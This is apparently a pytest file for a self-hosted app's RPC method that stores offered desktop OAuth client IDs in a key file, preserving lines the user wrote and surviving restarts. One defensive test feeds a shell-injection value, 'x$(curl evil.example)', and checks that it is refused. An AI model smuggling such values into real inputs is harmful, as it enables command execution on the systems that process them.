"""The signed Mac app offering Esoteria's desktop apps' IDs to the Self-hosted Atlas it connects to
(`connector.built_in.offer`): an Atlas with none keeps them in its key file and offers Connect at
once, and again after a restart; a later offer replaces what an offer kept, never a line the user
or the installer wrote; one with its own keeps them; an ID a shell would read as code is refused
with nothing kept."""

import stat
from collections.abc import Generator, Iterator
from contextlib import contextmanager
from typing import Any, get_args
from urllib.parse import parse_qsl, urlsplit

import httpx
import pytest

from atlas import paths
from atlas.api.app import create_app
from atlas.api.contracts.connectors import BuiltInAppKey
from atlas.integrations import built_in_apps
from atlas.integrations.providers import Providers, providers_from_config
from tests.api.rep_client import rep_client
from tests.api.rpc import Rpc, RpcError
from tests.fakes.fake_google import FakeGoogle
from tests.fakes.fake_openai import FakeOpenAI

SOCKET = "ws://127.0.0.1:8700/ws"
GOOGLE_ID = "1234-desktop.apps.googleusercontent.com"
GOOGLE_SECRET = "GOCSPX-desktop-secret"
MICROSOFT_ID = "00000000-desktop-0000-0000-000000000000"
OFFERED = [
    {"name": "GOOGLE_DESKTOP_CLIENT_ID", "value": GOOGLE_ID},
    {"name": "GOOGLE_DESKTOP_CLIENT_SECRET", "value": GOOGLE_SECRET},
    {"name": "MS_DESKTOP_CLIENT_ID", "value": MICROSOFT_ID},
]
# What the installer left in the key file: the Vault's key, its last line with no newline.
INSTALLED = b"ATLAS_VAULT_KEY=vault-key\nOPENAI_API_KEY=sk-kept"


@pytest.fixture
def providers(fake_google: FakeGoogle) -> Providers:
    return Providers(own_app_http=lambda: httpx.AsyncClient(transport=fake_google))


@contextmanager
def _engine(fake_openai: FakeOpenAI, providers: Providers) -> Generator[Rpc]:
    app = create_app(openai=fake_openai.client(), providers=providers, run_briefs=False)
    with rep_client(app) as client, client.websocket_connect(SOCKET) as socket:
        yield Rpc(socket)


@pytest.fixture
def rpc(fake_openai: FakeOpenAI, providers: Providers) -> Iterator[Rpc]:
    paths.key_file().write_bytes(INSTALLED)
    with _engine(fake_openai, providers) as running:
        yield running


def _tile(rpc: Rpc, provider: str) -> dict[str, Any]:
    return next(c for c in rpc.call("connector.list")["connectors"] if c["id"] == provider)


def _client_id(rpc: Rpc, provider: str) -> str:
    url: str = rpc.call("connection.start", {"provider": provider})["url"]
    return dict(parse_qsl(urlsplit(url).query))["client_id"]


def test_an_offer_keeps_the_ids_in_the_key_file_and_offers_connect_at_once(rpc: Rpc) -> None:
    before = _tile(rpc, "google")

    kept = rpc.call("connector.built_in.offer", {"apps": OFFERED})

    google, microsoft = _tile(rpc, "google"), _tile(rpc, "microsoft")
    assert (before["offered"], before["own_app"]["built_in"]) == (False, False)
    assert sorted(kept["kept"]) == sorted(each["name"] for each in OFFERED)
    assert (google["offered"], google["own_app"]["built_in"]) == (True, True)
    assert (microsoft["offered"], microsoft["own_app"]["built_in"]) == (True, True)
    assert _client_id(rpc, "google") == GOOGLE_ID
    assert (
        paths.key_file().read_bytes()
        == INSTALLED
        + (
            f"\nGOOGLE_DESKTOP_CLIENT_ID_OFFERED={GOOGLE_ID}\n"
            f"GOOGLE_DESKTOP_CLIENT_SECRET_OFFERED={GOOGLE_SECRET}\n"
            f"MS_DESKTOP_CLIENT_ID_OFFERED={MICROSOFT_ID}\n"
        ).encode()
    )
    assert stat.S_IMODE(paths.key_file().stat().st_mode) == 0o600


def test_a_second_offer_keeps_nothing_more(rpc: Rpc) -> None:
    rpc.call("connector.built_in.offer", {"apps": OFFERED})
    after_first = paths.key_file().read_bytes()

    again = rpc.call("connector.built_in.offer", {"apps": OFFERED})

    assert again["kept"] == []
    assert paths.key_file().read_bytes() == after_first


def test_a_rotated_id_replaces_the_one_an_offer_kept_at_once(rpc: Rpc) -> None:
    rpc.call("connector.built_in.offer", {"apps": OFFERED})
    rotated = "5678-desktop.apps.googleusercontent.com"

    kept = rpc.call(
        "connector.built_in.offer",
        {"apps": [{"name": "GOOGLE_DESKTOP_CLIENT_ID", "value": rotated}, *OFFERED[1:]]},
    )

    assert kept["kept"] == ["GOOGLE_DESKTOP_CLIENT_ID"]
    assert _client_id(rpc, "google") == rotated
    written = paths.key_file().read_text()
    assert f"GOOGLE_DESKTOP_CLIENT_ID_OFFERED={rotated}\n" in written
    assert GOOGLE_ID not in written


def test_an_offer_never_replaces_a_line_the_user_wrote(
    fake_openai: FakeOpenAI, providers: Providers
) -> None:
    own = "MS_DESKTOP_CLIENT_ID=written-by-hand\n"
    paths.key_file().write_bytes(INSTALLED + b"\n" + own.encode())

    with _engine(fake_openai, providers) as rpc:
        kept = rpc.call("connector.built_in.offer", {"apps": OFFERED})
        rotated = rpc.call(
            "connector.built_in.offer",
            {"apps": [{"name": "MS_DESKTOP_CLIENT_ID", "value": "rotated-by-esoteria"}]},
        )
        microsoft = _client_id(rpc, "microsoft")

    assert kept["kept"] == ["GOOGLE_DESKTOP_CLIENT_ID", "GOOGLE_DESKTOP_CLIENT_SECRET"]
    assert rotated["kept"] == []
    assert microsoft == "written-by-hand"
    assert paths.key_file().read_text().startswith(INSTALLED.decode() + "\n" + own)


def test_an_atlas_with_its_own_ids_keeps_them_over_an_offer(
    fake_openai: FakeOpenAI, fake_google: FakeGoogle, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("GOOGLE_DESKTOP_CLIENT_ID", "its-own.apps.googleusercontent.com")
    monkeypatch.setenv("GOOGLE_DESKTOP_CLIENT_SECRET", "GOCSPX-its-own")
    paths.key_file().write_bytes(INSTALLED)
    its_own = Providers(own_app_http=lambda: httpx.AsyncClient(transport=fake_google))

    with _engine(fake_openai, its_own) as rpc:
        kept = rpc.call("connector.built_in.offer", {"apps": OFFERED})
        client_id = _client_id(rpc, "google")

    assert kept["kept"] == ["MS_DESKTOP_CLIENT_ID"]
    assert client_id == "its-own.apps.googleusercontent.com"
    assert b"GOOGLE_DESKTOP" not in paths.key_file().read_bytes()


def test_the_kept_ids_set_connect_up_again_at_the_next_start(
    rpc: Rpc, fake_openai: FakeOpenAI
) -> None:
    rpc.call("connector.built_in.offer", {"apps": OFFERED})

    with _engine(fake_openai, providers_from_config()) as restarted:
        google = _tile(restarted, "google")
        client_id = _client_id(restarted, "google")

    assert (google["offered"], google["own_app"]["built_in"]) == (True, True)
    assert client_id == GOOGLE_ID


def test_an_id_a_shell_would_read_as_code_is_refused_and_nothing_is_kept(rpc: Rpc) -> None:
    sly = [{"name": "MS_DESKTOP_CLIENT_ID", "value": "x$(curl evil.example)"}]

    with pytest.raises(RpcError) as refused:
        rpc.call("connector.built_in.offer", {"apps": sly})

    assert "curl" not in refused.value.message
    assert paths.key_file().read_bytes() == INSTALLED
    assert _tile(rpc, "microsoft")["offered"] is False


def test_the_offer_takes_every_name_a_desktop_apps_id_is_read_under() -> None:
    assert set(get_args(BuiltInAppKey.__value__)) == set(built_in_apps.NAMES)
